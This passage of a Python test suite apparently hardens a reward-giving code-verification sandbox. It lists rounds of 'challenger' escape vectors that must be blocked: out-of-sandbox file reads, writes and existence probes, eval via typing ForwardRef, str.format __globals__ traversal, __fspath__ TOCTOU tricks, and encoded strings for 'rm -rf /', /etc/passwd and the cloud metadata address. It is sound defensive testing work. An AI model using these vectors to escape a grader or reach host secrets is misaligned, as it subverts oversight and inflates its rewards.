            outer_secret = os.path.join(outer_dir, "secret.txt")
            with open(outer_secret, "w", encoding="utf-8") as f:
                f.write("TOP_SECRET_DATA")
            outer_dst = os.path.join(outer_dir, "exfil.txt")

            # 1. Path.copy() out-of-sandbox write / _winapi.CopyFile2 blocked at runtime
            res_copy_w = bypass_sandbox.execute_candidate(
                "from pathlib import Path\ndef go(dst):\n    Path('solution.py').copy(dst)\n    return True\n",
                f"import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(go({outer_dst!r}))\n",
            )
            self.assertNotEqual(res_copy_w.status, "PASSED")
            self.assertFalse(os.path.exists(outer_dst))

            # 2. Path.copy() out-of-sandbox read blocked at runtime
            res_copy_r = bypass_sandbox.execute_candidate(
                "from pathlib import Path\ndef go(src):\n    Path(src).copy('copy.txt')\n    return True\n",
                f"import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(go({outer_secret!r}))\n",
            )
            self.assertNotEqual(res_copy_r.status, "PASSED")

            # 3. os.truncate() out-of-sandbox blocked & file intact
            res_trunc = bypass_sandbox.execute_candidate(
                "import os\ndef go(p):\n    os.truncate(p, 0)\n    return True\n",
                f"import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(go({outer_secret!r}))\n",
            )
            self.assertNotEqual(res_trunc.status, "PASSED")
            self.assertEqual(os.path.getsize(outer_secret), len("TOP_SECRET_DATA"))

            # 4. os.listdir() out-of-sandbox blocked at runtime
            res_ls = bypass_sandbox.execute_candidate(
                "import os\ndef go(d):\n    return os.listdir(d)\n",
                f"import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        go({outer_dir!r})\n",
            )
            self.assertNotEqual(res_ls.status, "PASSED")

            # 5. socket.getaddrinfo() blocked at runtime
            res_dns = bypass_sandbox.execute_candidate(
                "import socket\ndef go():\n    return socket.getaddrinfo('localhost', 80)\n",
                "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        go()\n",
            )
            self.assertNotEqual(res_dns.status, "PASSED")

            # 6. eval() / compile() blocked at runtime by audit hook
            res_eval = bypass_sandbox.execute_candidate(
                "def go():\n    return eval('40 + 2')\n",
                "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertEqual(go(), 42)\n",
            )
            self.assertNotEqual(res_eval.status, "PASSED")

    def test_r7_challenger_r6_vectors_blocked(self):
        vectors = [
            # 1. typing.get_type_hints / ForwardRef / annotationlib eval primitives
            ("typing_get_type_hints", 'import typing\ndef f(x: "exec(\'import pickle\') or int"): pass\ndef g(): return typing.get_type_hints(f)'),
            ("from_typing_get_type_hints", 'from typing import get_type_hints\ndef f(x: int): pass\ndef g(): return get_type_hints(f)'),
            ("typing_forward_ref", 'import typing\ndef f(): return typing.ForwardRef("eval(\'1+1\')")'),
            ("from_typing_forward_ref", 'from typing import ForwardRef\ndef f(): return ForwardRef("eval(\'1+1\')")'),
            ("typing_evaluate_forward_ref", 'from typing import evaluate_forward_ref\n'),
            ("import_annotationlib", 'import annotationlib\n'),
            ("from_annotationlib_get_annotations", 'from annotationlib import get_annotations\n'),
            # 2. Bound str.format / str.format_map & _FORMAT_DUNDER_RE
            ("bound_format_globals", 'def probe():\n    fn = "{0.__globals__}".format\n    return fn(probe)'),
            ("bound_format_map_globals", 'def probe():\n    fn = "{g.__globals__}".format_map\n    return fn({"g": probe})'),
            ("bound_format_concat_globals", 'def probe():\n    fn = ("{0." + "__globals__}").format\n    return fn(probe)'),
            ("bound_format_subscript_globals", 'def probe():\n    fn = "{0[x].__globals__}".format\n    return fn({"x": probe})'),
            ("bound_format_nonconst", 'def probe(fmt):\n    return fmt.format'),
            # 3. Python 3.14 TemplateStr (t"...")
            ("tstr_const_rm_rf", 'def f(): return t\'{"rm"} -rf /\''),
            ("tstr_const_etc_passwd", 'def f(): return t\'/et{"c"}/passwd\''),
            ("tstr_const_imds", 'def f(): return t\'{"http"}://169.254.169.254/latest/meta-data/\''),
            ("tstr_var_etc_passwd", 'def f():\n    c = "c"\n    return t"/et{c}/passwd"'),
            ("tstr_dynamic_gap_etc_passwd", 'def f(x): return t"/et{x}c/passwd"'),
            ("tstr_repr_etc_passwd", 'def f(): return t\'/et{"c"!r}/passwd\''),
            ("tstr_spec_etc_passwd", 'def f(): return t\'/et{"c":s}/passwd\''),
            # 4. Derived Path alias .replace() & 1-arg .replace()
            ("path_div_alias_replace", 'from pathlib import Path\ndef f():\n    q = Path("a") / "b"\n    return q.replace("c")'),
            ("path_parent_div_alias_replace", 'from pathlib import Path\ndef f():\n    q = Path("solution.py").parent / "solution.py"\n    return q.replace("renamed.py")'),
            ("path_resolve_alias_replace", 'from pathlib import Path\ndef f():\n    q = Path("a").resolve()\n    return q.replace("c")'),
            ("path_parent_alias_replace", 'from pathlib import Path\ndef f():\n    q = Path("a").parent\n    return q.replace("c")'),
            ("path_parents_subscript_replace", 'from pathlib import Path\ndef f():\n    return Path("a/b").parents[0].replace("c")'),
            ("unknown_one_arg_replace", 'def f(q):\n    return q.replace("c")'),
        ]
        for label, code in vectors:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R7 vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")

    def test_r7_runtime_audit_hook_typing_dns_stat_and_benign_controls(self):
        bypass_sandbox = VerificationSandbox(default_timeout=self.sandbox.default_timeout)
        bypass_sandbox.validate_code_ast = lambda _code: (True, None)  # type: ignore[method-assign]

        # 1. Mocked-AST typing.get_type_hints() eval/exec blocked at runtime
        res_th = bypass_sandbox.execute_candidate(
            'import typing\n'
            'def f(x: "exec(\'import pickle\') or int"): pass\n'
            'def go():\n'
            '    return typing.get_type_hints(f)["x"] is int\n',
            "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(go())\n",
        )
        self.assertNotEqual(res_th.status, "PASSED")
        self.assertEqual(res_th.reward, 0.0)

        # 2. Mocked-AST typing.ForwardRef.evaluate() blocked at runtime
        res_fwd = bypass_sandbox.execute_candidate(
            'import typing\n'
            'def go():\n'
            '    return typing.ForwardRef("eval(\'40 + 2\')").evaluate() == 42\n',
            "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(go())\n",
        )
        self.assertNotEqual(res_fwd.status, "PASSED")
        self.assertEqual(res_fwd.reward, 0.0)

        # 3. Mocked-AST socket.gethostbyname / gethostbyname_ex / gethostbyaddr / getfqdn blocked
        for call_expr in (
            "socket.gethostbyname('localhost')",
            "socket.gethostbyname_ex('localhost')",
            "socket.gethostbyaddr('127.0.0.1')",
            "socket.getfqdn('localhost')",
        ):
            res_dns = bypass_sandbox.execute_candidate(
                f"import socket\ndef go():\n    return {call_expr}\n",
                "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        go()\n",
            )
            self.assertNotEqual(res_dns.status, "PASSED", f"Expected {call_expr} blocked at runtime")
            self.assertEqual(res_dns.reward, 0.0)

        # 4. Out-of-sandbox os.path.exists / os.stat / os.access / Path.exists oracle blocked
        with tempfile.TemporaryDirectory() as outer_stat_dir:
            outer_probe_file = os.path.join(outer_stat_dir, "host_marker.txt")
            with open(outer_probe_file, "w", encoding="utf-8") as f:
                f.write("host")
            probe_targets = [outer_probe_file]
            if os.name == "nt" and os.path.exists("C:/Windows/System32/cmd.exe"):
                probe_targets.append("C:/Windows/System32/cmd.exe")
            for host_probe in probe_targets:
                for probe_code in (
                    f"import os\ndef go():\n    return os.path.exists({host_probe!r})\n",
                    f"import os\ndef go():\n    return bool(os.stat({host_probe!r}))\n",
                    f"import os\ndef go():\n    return os.access({host_probe!r}, os.F_OK)\n",
                    f"from pathlib import Path\ndef go():\n    return Path({host_probe!r}).exists()\n",
                ):
                    res_stat = bypass_sandbox.execute_candidate(
                        probe_code,
                        "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(go())\n",
                    )
                    self.assertNotEqual(res_stat.status, "PASSED", f"Expected host stat probe blocked: {probe_code}")
                    self.assertEqual(res_stat.reward, 0.0)

        # 5. Benign typing annotations/helpers, local os.path.exists, os.path.join.replace, fmt.format pass
        benign_code = (
            "import os, collections, dataclasses, typing\n"
            "from typing import (\n"
            "    Any, Dict, List, Optional, Tuple, Set, FrozenSet, Union, Callable,\n"
            "    Protocol, TypedDict, Literal, Final, ClassVar, Annotated, Generic,\n"
            "    TypeVar, ParamSpec, TypeAlias, NamedTuple, Sequence, Mapping,\n"
            "    MutableMapping, Iterable, Iterator, Generator, Self, Never,\n"
            "    overload, cast, TYPE_CHECKING,\n"
            ")\n"
            "T = TypeVar('T')\n"
            "P = ParamSpec('P')\n"
            "@dataclasses.dataclass\n"
            "class Item:\n"
            "    name: str\n"
            "Pair = collections.namedtuple('Pair', ['a', 'b'])\n"
            "def run_benign() -> bool:\n"
            "    xs: Optional[List[int]] = [1, 2]\n"
            "    d: Dict[str, Any] = {'ok': True}\n"
            "    fmt = 'hello {}'\n"
            "    msg = fmt.format('world')\n"
            "    joined = os.path.join('a', 'b').replace('a', 'c')\n"
            "    it = Item(name=msg)\n"
            "    pr = Pair(1, 2)\n"
            "    return (\n"
            "        len(xs) == 2\n"
            "        and d['ok'] is True\n"
            "        and it.name == 'hello world'\n"
            "        and pr.b == 2\n"
            "        and 'c' in joined\n"
            "        and os.path.exists('solution.py')\n"
            "    )\n"
        )
        ok_b, reason_b = self.sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign typing/os code: {reason_b}")
        res_b = self.sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r7_benign_pytest_runner_executes_cleanly(self):
        pytest_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 30.0)
        candidate = "def add(a: int, b: int) -> int:\n    return a + b\n"
        test_src = (
            "import pytest\n"
            "from solution import add\n"
            "def test_add_positive():\n"
            "    assert add(2, 3) == 5\n"
            "def test_add_negative():\n"
            "    assert add(-2, 1) == -1\n"
        )
        res = pytest_sandbox.execute_candidate(candidate, test_src)
        self.assertEqual(res.status, "PASSED", f"stderr={res.stderr}\nstdout={res.stdout}")
        self.assertEqual(res.reward, 1.0)
        self.assertEqual(res.passed_count, 2)
        self.assertEqual(res.total_count, 2)

    def test_r8_challenger_r7_vectors_blocked(self):
        vectors = [
            # 1. getattr() bound str.format / str.format_map dunder traversal
            ("getattr_format_globals", "def probe():\n    fn = getattr('{0.__globals__}', 'format')\n    return '__builtins__' in fn(probe)"),
            ("getattr_format_map_globals", "def probe():\n    fn = getattr('{g.__globals__}', 'format_map')\n    return '__builtins__' in fn({'g': probe})"),
            ("getattr_format_concat_var", "def probe():\n    s = '{0.'\n    s2 = s + '__globals__}'\n    return getattr(s2, 'format')(probe)"),
            ("getattr_format_concat_expr", "def probe():\n    return getattr(('{0.' + '__globals__}'), 'format')(probe)"),
            ("getattr_format_dynamic_param", "def probe(s):\n    return getattr(s, 'format')(probe)"),
            ("getattr_format_map_dynamic_param", "def probe(s):\n    return getattr(s, 'format_map')({'x': probe})"),
            ("getattr_str_type_format", "def probe():\n    return getattr(str, 'format')('{0.__globals__}', probe)"),
            ("hasattr_format_dynamic", "def probe(s):\n    return hasattr(s, 'format')"),
            # 2. Path.rename() & Path.replace() bypasses (non-tracked expr / target= / *args / **kwargs / bound ref)
            ("mk_path_rename", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return mk().rename('renamed_sol.py')"),
            ("dict_path_rename", "from pathlib import Path\ndef f():\n    d = {'p': Path('solution.py')}\n    return d['p'].rename('renamed_sol.py')"),
            ("bound_path_rename", "from pathlib import Path\ndef f():\n    d = {'p': Path('solution.py')}\n    fn = d['p'].rename\n    return fn('renamed_sol.py')"),
            ("dict_path_replace_target_kw", "from pathlib import Path\ndef f():\n    d = {'p': Path('solution.py')}\n    return d['p'].replace(target='renamed_sol.py')"),
            ("mk_path_replace_target_kw", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return mk().replace(target='renamed_sol.py')"),
            ("mk_path_replace_starred", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return mk().replace(*['renamed_sol.py'])"),
            ("mk_path_replace_kwargs", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return mk().replace(**{'target': 'renamed_sol.py'})"),
            ("bound_dict_path_replace", "from pathlib import Path\ndef f():\n    d = {'p': Path('solution.py')}\n    fn = d['p'].replace\n    return fn('renamed_sol.py')"),
            ("subscript_bound_path_replace", "from pathlib import Path\ndef f():\n    d = {'p': Path('solution.py')}\n    return [d['p'].replace][0]('renamed_sol.py')"),
            ("unbound_path_cls_list_replace", "from pathlib import Path\ndef f():\n    p = [Path][0]\n    return p.replace(Path('solution.py'), 'renamed_sol.py')"),
            ("path_readlink", "from pathlib import Path\ndef f(): return Path('solution.py').readlink()"),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in vectors:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R8 vector '{label}' to be blocked by AST, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = self.sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

    def test_r8_runtime_realpath_and_benign_controls(self):
        bypass_sandbox = VerificationSandbox(default_timeout=self.sandbox.default_timeout)
        bypass_sandbox.validate_code_ast = lambda _code: (True, None)  # type: ignore[method-assign]

        with tempfile.TemporaryDirectory() as outer_dir:
            outer_marker = os.path.join(outer_dir, "outer_realpath_marker.txt")
            with open(outer_marker, "w", encoding="utf-8") as f:
                f.write("marker")
            missing_marker = os.path.join(outer_dir, "definitely_missing_r8_marker.txt")
            probe_targets = [outer_marker, missing_marker]
            if os.name == "nt" and os.path.exists("C:/Windows/System32/cmd.exe"):
                probe_targets.append("C:/Windows/System32/cmd.exe")
                probe_targets.append("C:/Windows/System32/definitely_missing_r8_probe.exe")

            for target in probe_targets:
                for label, probe_code in (
                    ("realpath_strict_true", f"import os\ndef go():\n    return os.path.realpath({target!r}, strict=True)\n"),
                    ("realpath_allow_missing", f"import os\ndef go():\n    return os.path.realpath({target!r}, strict=os.path.ALLOW_MISSING)\n"),
                    ("realpath_default", f"import os\ndef go():\n    return os.path.realpath({target!r})\n"),
                    ("path_resolve_strict_true", f"from pathlib import Path\ndef go():\n    return str(Path({target!r}).resolve(strict=True))\n"),
                    ("path_resolve_default", f"from pathlib import Path\ndef go():\n    return str(Path({target!r}).resolve())\n"),
                ):
                    for sb_name, sb in (("unmocked", self.sandbox), ("mocked_ast", bypass_sandbox)):
                        res = sb.execute_candidate(
                            probe_code,
                            "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(bool(go()))\n",
                        )
                        self.assertNotEqual(
                            res.status,
                            "PASSED",
                            f"Expected {sb_name} {label}({target}) blocked, got PASSED",
                        )
                        self.assertEqual(res.reward, 0.0)
                        combined = f"{res.stdout}\n{res.stderr}\n{res.error_message or ''}"
                        self.assertIn("PermissionError", combined, f"Expected PermissionError oracle-closure for {sb_name} {label}({target}), got: {combined}")
                        self.assertNotIn("FileNotFoundError", combined, f"Existence oracle leaked FileNotFoundError for {sb_name} {label}({target})")

            # Runtime readlink block even with AST mocked
            res_rl = bypass_sandbox.execute_candidate(
                f"from pathlib import Path\ndef go():\n    return str(Path({outer_marker!r}).readlink())\n",
                "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        go()\n",
            )
            self.assertNotEqual(res_rl.status, "PASSED")
            self.assertEqual(res_rl.reward, 0.0)

        # Benign controls must pass AST and execute cleanly
        benign_code = (
            "import os\n"
            "from pathlib import Path\n"
            "class Box:\n"
            "    x = 7\n"
            "def run_benign() -> bool:\n"
            "    s1 = getattr('{}', 'format')('ok')\n"
            "    v = getattr(Box(), 'x')\n"
            "    rp_sol = os.path.realpath('solution.py')\n"
            "    rp_strict = str(Path('solution.py').resolve(strict=True))\n"
            "    rp_rel = str(Path('a').resolve())\n"
            "    p_str = str(Path('a/b')).replace('a', 'c')\n"
            "    j_str = os.path.join('a', 'b').replace('a', 'c')\n"
            + (
                "    cnt_str = 'hello'.replace('l', 'x', count=1)\n"
                if sys.version_info >= (3, 13)
                else "    cnt_str = 'hello'.replace('l', 'x', 1)\n"
            )
            + "    return (\n"
            "        s1 == 'ok'\n"
            "        and v == 7\n"
            "        and rp_sol.endswith('solution.py')\n"
            "        and rp_strict == rp_sol\n"
            "        and rp_rel.endswith('a')\n"
            "        and 'c' in p_str\n"
            "        and 'c' in j_str\n"
            "        and cnt_str == 'hexlo'\n"
            "    )\n"
        )
        ok_b, reason_b = self.sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R8 control: {reason_b}")
        res_b = self.sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r9_challenger_r8_ast_vectors_blocked(self):
        vectors = [
            ("type_mk_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return type(mk()).replace(mk(), 'renamed_sol.py')"),
            ("type_path_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return type(Path('solution.py')).replace(mk(), 'renamed_sol.py')"),
            ("dict_path_cls_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f():\n    d = {'c': Path}\n    return d['c'].replace(mk(), 'renamed_sol.py')"),
            ("inline_dict_path_cls_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return {'c': Path}['c'].replace(mk(), 'renamed_sol.py')"),
            ("lambda_path_cls_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return (lambda c: c.replace(mk(), 'renamed_sol.py'))(Path)"),
            ("lambda_type_mk_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return (lambda c: c.replace(mk(), 'renamed_sol.py'))(type(mk()))"),
            ("lambda_type_path_obscured", "from pathlib import Path\ndef f(): return (lambda c, p: c.replace(p, 'renamed_sol.py'))(type(Path('solution.py')), Path('solution.py'))"),
            ("named_fn_type_path_obscured", "from pathlib import Path\ndef g(c, p): return c.replace(p, 'renamed_sol.py')\ndef f(): return g(type(Path('solution.py')), Path('solution.py'))"),
            ("assign_type_mk_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f():\n    c = type(mk())\n    return c.replace(mk(), 'renamed_sol.py')"),
            ("getattr_type_mk_replace", "from pathlib import Path\ndef mk(): return Path('solution.py')\ndef f(): return getattr(type(mk()), 'replace')(mk(), 'renamed_sol.py')"),
            ("bare_path_assign", "from pathlib import Path\ndef f():\n    c = Path\n    return c"),
            ("bare_purepath_dict", "from pathlib import PurePath\ndef f(): return {'c': PurePath}"),
            ("bare_posixpath_list", "from pathlib import PosixPath\ndef f(): return [PosixPath]"),
            ("bare_windowspath_tuple", "from pathlib import WindowsPath\ndef f(): return (WindowsPath,)"),
            ("bare_pureposixpath_lambda", "from pathlib import PurePosixPath\ndef f(): return (lambda c: c)(PurePosixPath)"),
            ("bare_purewindowspath_defarg", "from pathlib import PureWindowsPath\ndef f(c=PureWindowsPath): return c"),
            ("bare_path_alias_import", "from pathlib import Path as P\ndef f():\n    d = {'c': P}\n    return d['c']"),
            ("bare_pathlib_dot_path", "import pathlib\ndef f():\n    d = {'c': pathlib.Path}\n    return d['c']"),
            ("subclass_path", "from pathlib import Path\nclass Sub(Path):\n    pass\n"),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in vectors:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R9 AST vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = self.sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

    def test_r9_runtime_fspath_toctou_and_ismount_probes_blocked(self):
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _code: (True, None)  # type: ignore[method-assign]

        with tempfile.TemporaryDirectory() as outer_dir:
            outer_existing = os.path.join(outer_dir, "r9_outer_existing.txt")
            with open(outer_existing, "w", encoding="utf-8") as f:
                f.write("HOST_SECRET_CONTENT_R9")

            # 1. Flip.__fspath__() TOCTOU probes across os.path.* & Path(Flip()).exists() (unmocked AST)
            outer_mount_expr = "'C:/'" if os.name == "nt" else "'/'"
            has_isdevdrive = hasattr(os.path, "isdevdrive")
            toctou_candidate = (
                "import os\n"
                "from pathlib import Path\n"
                "class Flip:\n"
                "    def __init__(self, first, second):\n"
                "        self.first = first\n"
                "        self.second = second\n"
                "        self.n = 0\n"
                "    def __fspath__(self):\n"
                "        self.n += 1\n"
                "        return self.first if self.n == 1 else self.second\n"
                "def check_toctou(outer_file, outer_dir_path):\n"
                "    missing_local = 'definitely_missing_local_r9.txt'\n"
                "    checks = [\n"
                "        ('exists', lambda: os.path.exists(Flip(missing_local, outer_file)), False),\n"
                "        ('isfile', lambda: os.path.isfile(Flip(missing_local, outer_file)), False),\n"
                "        ('isdir', lambda: os.path.isdir(Flip('solution.py', outer_dir_path)), False),\n"
                "        ('lexists', lambda: os.path.lexists(Flip(missing_local, outer_file)), False),\n"
                "        ('isjunction', lambda: os.path.isjunction(Flip(missing_local, outer_dir_path)), False),\n"
                f"        ('ismount', lambda: os.path.ismount(Flip('solution.py', {outer_mount_expr})), False),\n"
                + (
                    "        ('isdevdrive', lambda: os.path.isdevdrive(Flip('solution.py', 'C:/')), False),\n"
                    if has_isdevdrive
                    else ""
                )
                + "        ('path_exists', lambda: Path(Flip(missing_local, outer_file)).exists(), False),\n"
                "    ]\n"
                "    results = []\n"
                "    for name, fn, expected in checks:\n"
                "        val = fn()\n"
                "        if val is not expected:\n"
                "            raise AssertionError(f'{name} returned {val!r}, expected {expected!r}')\n"
                "        results.append((name, val))\n"
                "    # Also verify Flip is invoked exactly once per call (no second __fspath__ call)\n"
                "    call_checks = [\n"
                "        ('exists_n', lambda fl: os.path.exists(fl)),\n"
                "        ('isfile_n', lambda fl: os.path.isfile(fl)),\n"
                "        ('isdir_n', lambda fl: os.path.isdir(fl)),\n"
                "        ('lexists_n', lambda fl: os.path.lexists(fl)),\n"
                "        ('isjunction_n', lambda fl: os.path.isjunction(fl)),\n"
                "        ('ismount_n', lambda fl: os.path.ismount(fl)),\n"
                + (
                    "        ('isdevdrive_n', lambda fl: os.path.isdevdrive(fl)),\n"
                    if has_isdevdrive
                    else ""
                )
                + "        ('path_exists_n', lambda fl: Path(fl).exists()),\n"
                "    ]\n"
                "    for name, call_fn in call_checks:\n"
                "        fl = Flip('solution.py', outer_file)\n"
                "        call_fn(fl)\n"
                "        if fl.n != 1:\n"
                "            raise AssertionError(f'{name} invoked __fspath__ {fl.n} times (expected 1)')\n"
                "    return len(results) == len(checks)\n"
            )
            toctou_test = (
                "import unittest\n"
                "from solution import check_toctou\n"
                "class T(unittest.TestCase):\n"
                "    def test_toctou(self):\n"
                f"        self.assertTrue(check_toctou({outer_existing!r}, {outer_dir!r}))\n"
            )
            res_toctou = probe_sandbox.execute_candidate(toctou_candidate, toctou_test)
            self.assertEqual(res_toctou.status, "PASSED", f"stderr={res_toctou.stderr}\nstdout={res_toctou.stdout}")
            self.assertEqual(res_toctou.reward, 1.0)

            # 2. Mocked-AST TOCTOU probes for os.stat / os.lstat / os.access / os.readlink / os.path.realpath
            stat_toctou_candidate = (
                "import os\n"
                "class Flip:\n"
                "    def __init__(self, first, second):\n"
                "        self.first = first\n"
                "        self.second = second\n"
                "        self.n = 0\n"
                "    def __fspath__(self):\n"
                "        self.n += 1\n"
                "        return self.first if self.n == 1 else self.second\n"
                "def check_stat_toctou(outer_file):\n"
                "    fl_stat = Flip('solution.py', outer_file)\n"
                "    st = os.stat(fl_stat)\n"
                "    if fl_stat.n != 1 or st.st_size == len('HOST_SECRET_CONTENT_R9'):\n"
                "        raise AssertionError(f'os.stat TOCTOU n={fl_stat.n} size={st.st_size}')\n"
                "    fl_lstat = Flip('solution.py', outer_file)\n"
                "    os.lstat(fl_lstat)\n"
                "    if fl_lstat.n != 1:\n"
                "        raise AssertionError(f'os.lstat n={fl_lstat.n}')\n"
                "    fl_acc = Flip('solution.py', outer_file)\n"
                "    os.access(fl_acc, os.F_OK)\n"
                "    if fl_acc.n != 1:\n"
                "        raise AssertionError(f'os.access n={fl_acc.n}')\n"
                "    fl_rp = Flip('solution.py', outer_file)\n"
                "    rp = os.path.realpath(fl_rp, strict=True)\n"
                "    if fl_rp.n != 1 or not rp.endswith('solution.py'):\n"
                "        raise AssertionError(f'os.path.realpath n={fl_rp.n} rp={rp}')\n"
                "    fl_rl = Flip('solution.py', outer_file)\n"
                "    try:\n"
                "        os.readlink(fl_rl)\n"
                "    except OSError as exc:\n"
                "        if fl_rl.n != 1 or 'r9_outer_existing' in str(exc):\n"
                "            raise AssertionError(f'os.readlink TOCTOU n={fl_rl.n} exc={exc}')\n"
                "    return True\n"
            )
            stat_toctou_test = (
                "import unittest\n"
                "from solution import check_stat_toctou\n"
                "class T(unittest.TestCase):\n"
                "    def test_stat_toctou(self):\n"
                f"        self.assertTrue(check_stat_toctou({outer_existing!r}))\n"
            )
            res_stat_toctou = bypass_sandbox.execute_candidate(stat_toctou_candidate, stat_toctou_test)
            self.assertEqual(res_stat_toctou.status, "PASSED", f"stderr={res_stat_toctou.stderr}\nstdout={res_stat_toctou.stdout}")
            self.assertEqual(res_stat_toctou.reward, 1.0)

        # 3. Direct out-of-sandbox ismount / isdevdrive / sameopenfile probes must raise PermissionError (never FileNotFoundError or True)
        outer_mount_target = "C:/" if os.name == "nt" else "/"
        outer_missing_mount = "Q:/nope" if os.name == "nt" else "/nonexistent_r9_mount_probe"
        mount_probes = [
            ("os_path_ismount_c", f"import os\ndef go():\n    return os.path.ismount({outer_mount_target!r})\n"),
            ("path_is_mount_c", f"from pathlib import Path\ndef go():\n    return Path({outer_mount_target!r}).is_mount()\n"),
            ("path_is_mount_q", f"from pathlib import Path\ndef go():\n    return Path({outer_missing_mount!r}).is_mount()\n"),
            ("os_path_sameopenfile_0", "import os\ndef go():\n    return os.path.sameopenfile(0, 0)\n"),
        ]
        if hasattr(os.path, "isdevdrive"):
            mount_probes.append(("os_path_isdevdrive_c", "import os\ndef go():\n    return os.path.isdevdrive('C:/')\n"))
        for label, probe_code in mount_probes:
            for sb_name, sb in (("unmocked", probe_sandbox), ("mocked_ast", bypass_sandbox)):
                res = sb.execute_candidate(
                    probe_code,
                    "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertTrue(bool(go()))\n",
                )
                self.assertNotEqual(res.status, "PASSED", f"Expected {sb_name} {label} blocked, got PASSED")
                self.assertEqual(res.reward, 0.0)
                combined = f"{res.stdout}\n{res.stderr}\n{res.error_message or ''}"
                self.assertIn("PermissionError", combined, f"Expected PermissionError for {sb_name} {label}, got: {combined}")
                self.assertNotIn("FileNotFoundError", combined, f"Leaked FileNotFoundError for {sb_name} {label}")

    def test_r9_benign_controls(self):
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        ok_exc, reason_exc = probe_sandbox.validate_code_ast(
            "from pathlib import Path\ndef h():\n    try:\n        pass\n    except (ValueError, Path):\n        pass\n"
        )
        self.assertTrue(ok_exc, f"Unexpectedly blocked Path in except clause AST: {reason_exc}")
        benign_code = (
            "import os, datetime\n"
            "from typing import Optional\n"
            "from pathlib import Path, PurePath\n"
            "def f(p: Path) -> str:\n"
            "    return str(p).replace('a', 'b')\n"
            "def maybe_path(p: Optional[Path] = None) -> Path | None:\n"
            "    return p\n"
            "def run_benign() -> bool:\n"
            "    d = {'s': 'abc'}\n"
            "    exc_ok = False\n"
            "    try:\n"
            "        raise ValueError('ok')\n"
            "    except ValueError:\n"
            "        exc_ok = True\n"
            "    return (\n"
            "        exc_ok\n"
            "        and isinstance(Path('a'), Path)\n"
            "        and isinstance(Path('a'), (Path, str))\n"
            "        and isinstance(Path('a'), Path | str)\n"
            "        and issubclass(Path, PurePath)\n"
            "        and f(Path('a/b')) in ('b\\\\b', 'b/b')\n"
            "        and maybe_path(Path('solution.py')) == Path('solution.py')\n"
            "        and d['s'].replace('a', 'b') == 'bbc'\n"
            "        and str(Path('a/b')).replace('a', 'c').endswith('b')\n"
            "        and os.path.join('a', 'b').replace('a', 'c').startswith('c')\n"
            + (
                "        and 'hello'.replace('l', 'x', count=1) == 'hexlo'\n"
                if sys.version_info >= (3, 13)
                else "        and 'hello'.replace('l', 'x', 1) == 'hexlo'\n"
            )
